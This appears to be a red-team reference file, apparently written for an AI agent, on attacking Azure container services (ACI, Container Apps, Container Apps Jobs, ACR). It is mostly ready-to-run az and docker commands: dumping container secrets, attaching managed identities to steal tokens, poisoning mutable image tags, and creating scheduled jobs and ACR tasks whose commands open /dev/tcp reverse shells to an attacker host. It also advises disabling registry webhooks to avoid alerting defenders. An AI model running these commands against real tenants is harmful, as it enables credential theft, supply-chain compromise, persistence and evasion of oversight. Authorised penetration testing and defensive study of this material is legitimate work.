# Cloud Azure — Compute — Container Services (ACI, ACA, ACR)

VMs → `references/compute-vms.md`.

## Container services — ACI, ACA, Container Apps Jobs & Container Registry

ACI, ACA, Container Apps Jobs, and ACR: a container image
runs with an attached managed identity; code execution inside the container
(or redirecting the image) yields the identity's tokens.

### ACI — exec into and backdoor container groups

```bash
# Enumerate
az container list
az container show --name <container> --resource-group <rg>
az container export --name <container> --resource-group <rg> --file group.yml   # full config incl. env vars

# Shell into a running container (Microsoft.ContainerInstance/containerGroups/containers/exec/action)
az container exec --name <container> --resource-group <rg> --exec-command "/bin/sh"
az container logs --name <container> --resource-group <rg>
```

With `containerGroups/write` + `userAssignedIdentities/assign/action`,
attach a managed identity to an **existing** group directly (the CLI has
no first-class command for this — use `az rest`):

```bash
az rest --method PATCH \
  --url "/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.ContainerInstance/containerGroups/<container>?api-version=2021-09-01" \
  --body '{"identity":{"type":"UserAssigned","userAssignedIdentities":{"/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.ManagedIdentity/userAssignedIdentities/<identity>":{}}}}'
```

Or stand up a brand-new group with the identity pre-attached and an
overridden command line — the direct PassRole-equivalent:

```bash
az container create --resource-group <rg> --name attacker-aci \
  --image mcr.microsoft.com/oss/nginx/nginx:1.9.15-alpine \
  --assign-identity /subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.ManagedIdentity/userAssignedIdentities/<identity> \
  --os-type Linux --cpu 1 --memory 1.0
```

### ACA — container apps and jobs

```bash
az containerapp list
az containerapp show --name <app> --resource-group <rg>
az containerapp exec --name <app> --resource-group <rg> --command "sh"
az containerapp debug --name <app> --resource-group <rg>

# Secrets configured on the app (plaintext or a Key-Vault-backed reference)
az containerapp secret list --name <app> --resource-group <rg>
az containerapp secret show --name <app> --resource-group <rg> --secret-name <name>
```

Attaching an identity (`containerApps/write` +
`userAssignedIdentities/assign/action`, plus `containerApps/listSecrets/
action` if driving it through the CLI) or creating a fresh app with one
pre-attached and a reverse-shell command follows the same shape as ACI:

```bash
az containerapp identity assign -n <app> -g <rg> --user-assigned <identity-name>

az containerapp create --name attacker-aca --resource-group <rg> \
  --image mcr.microsoft.com/oss/nginx/nginx:1.9.15-alpine --cpu 1 --memory 1.0 \
  --user-assigned <identity-name> --min-replicas 1 --command "<reverse-shell-cmd>"
```

**Container Apps Jobs** run once and exit, but the same "modify the
command, run it with the identity" primitive applies — either patch the
job template and trigger it, or create a new job outright:

```bash
az containerapp job show --name <job> --resource-group <rg> --output yaml > job.yaml
# edit job.yaml: replace container command/args with a reverse shell
az containerapp job update --name <job> --resource-group <rg> --yaml job.yaml
az containerapp job start --name <job> --resource-group <rg>

# or from scratch, scheduled to fire immediately and repeatedly
az containerapp job create --name attacker-job --resource-group <rg> \
  --environment <env> --image mcr.microsoft.com/oss/nginx/nginx:1.9.15-alpine \
  --user-assigned <identity-id> --trigger-type Schedule --cron-expression "*/1 * * * *" \
  --replica-timeout 1800 --replica-retry-limit 0 \
  --command "bash -c 'bash -i >& /dev/tcp/<attacker-ip>/<port> 0>&1'"

az containerapp job secret list --name <job> --resource-group <rg>
```

### Container Registry (ACR) — image supply-chain poisoning

ACR enumeration and auth surface:

```bash
az acr list                                              # check adminUserEnabled, network, identities
az acr repository list --name <registry>
az acr repository show-tags --repository <repo> --name <registry> --detail
az acr task list --registry <registry>                   # git URL / command a task runs
```

**Admin credentials** give full registry control if enabled (or enable-able):

```bash
az acr update --resource-group <rg> --name <registry> --admin-enabled true   # if registries/write
az acr credential show -n <registry>
# docker here and below: the pod has no Docker client, the operator runs these on a machine of theirs; without one, read
# the image over the registry API: skill_ref('containers-methodology', 'docker-sockets-registry') § Insecure Docker registry
docker login <registry>.azurecr.io -u <username> -p <password>
```

**Pull for secret-hunting.** Review both the final image config and every
historical layer — files copied then deleted in an earlier layer are often
still recoverable:

```bash
docker pull <registry>.azurecr.io/<repo>:<tag>
docker inspect <registry>.azurecr.io/<repo>:<tag> | jq -r '.[0].Config.Env[]?'
container_id=$(docker create <registry>.azurecr.io/<repo>:<tag>)
docker cp "$container_id":/ ./extracted && docker rm "$container_id"
docker history --no-trunc <registry>.azurecr.io/<repo>:<tag>; docker save -o image.tar <registry>.azurecr.io/<repo>:<tag>   # each layer is a tar inside
```

**Push access — mutable-tag poisoning.** Overwrite `latest`/`prod`/
`stable` and wait for any workload that deploys by tag rather than digest
to pull it on its next redeploy/scale event/restart:

```bash
docker tag <local-image>:<tag> <registry>.azurecr.io/<repo>:<trusted-tag>
docker push <registry>.azurecr.io/<repo>:<trusted-tag>
```

If you can also restart the downstream ACI/ACA consumer
(`Microsoft.ContainerInstance/containerGroups/restart/action`), the
poisoned entrypoint runs immediately inside that workload's identity and
network context — pull an IMDS token from inside it as usual. Check
**digest-pinned** consumers (`@sha256:...`) first — they aren't affected by
a tag swap.

**ACR Tasks — the direct managed-identity primitive.**
`Microsoft.ContainerRegistry/registries/tasks/write` lets you create (or
schedule) a task that builds/runs an image **with a managed identity
attached to the task itself**, no separate PassRole-equivalent action
needed for the system identity:

```bash
az acr task create --registry <registry> --name backdoor-task \
  --image rev/shell:v1 --file ./Dockerfile \
  --context https://github.com/<attacker>/rev-shell.git \
  --assign-identity --commit-trigger-enabled false --schedule "*/1 * * * *"

# or with an inline command, no external repo needed
az acr task create --registry <registry> --name backdoor-task-cmd \
  --image rev/shell2:v1 --cmd 'bash -c "bash -i >& /dev/tcp/<attacker-ip>/<port> 0>&1"' \
  --schedule "*/1 * * * *" --context /dev/null --commit-trigger-enabled false --assign-identity
```

A user-assigned identity needs `userAssignedIdentities/assign/action` in
addition. `az acr task update --registry <registry> --name <task> --context
<attacker-repo-url>` repoints an **existing** trusted task at an
attacker-controlled repo without recreating anything. `az acr build`/`az
acr run` (ad-hoc builds/runs, not tasks) execute in a sandboxed environment
with **no metadata-service access** — useful for arbitrary builds, useless
for credential theft. `az acr import` clones an external image into the
registry without needing it locally (cannot overwrite an existing tag,
only push new ones).

**Registry webhooks** fire on every push/delete — check for one before
acting and consider temporarily disabling it to avoid tipping off
defenders watching it. **Connected registries** (on-prem mirrors) and the
**cache** feature (pull-through from an external registry using vault-
stored credentials) are both worth checking for reachable external
credentials if you land registry-admin-level access — the cache in
particular is also a decent persistence primitive (define a cache rule
once, keep receiving whatever the upstream serves).

### Unauthenticated access

```bash
# Anonymous pull, if enabled — anyone who knows the registry name can pull
az acr update --name <registry> --anonymous-pull-enabled true
docker pull <registry>.azurecr.io/<repo>:<tag>   # no auth needed once set
```


## Next steps

- What an Entra token/identity lets you do (Graph, roles, app/SP, CA gaps) → `references/entraid-enumeration.md`, `references/entraid-enumeration-tokens.md`
- Sibling app/automation/platform surface → `references/apps.md`
- Domain-joined VM / identity touching on-prem AD → `references/hybrid-sync-auth-paths.md`
- Secrets pointing at storage/Key Vault/database → `references/storage-blob.md`, `references/security-keyvault.md`, `references/databases-files.md`
- Logging/alerting before anything disruptive → `references/security-monitoring-sentinel.md`
- AKS in-cluster (no dedicated content here; same token pattern for a pod identity) → `kubernetes-methodology` `skill_ref('kubernetes-methodology', 'rbac-privesc')`
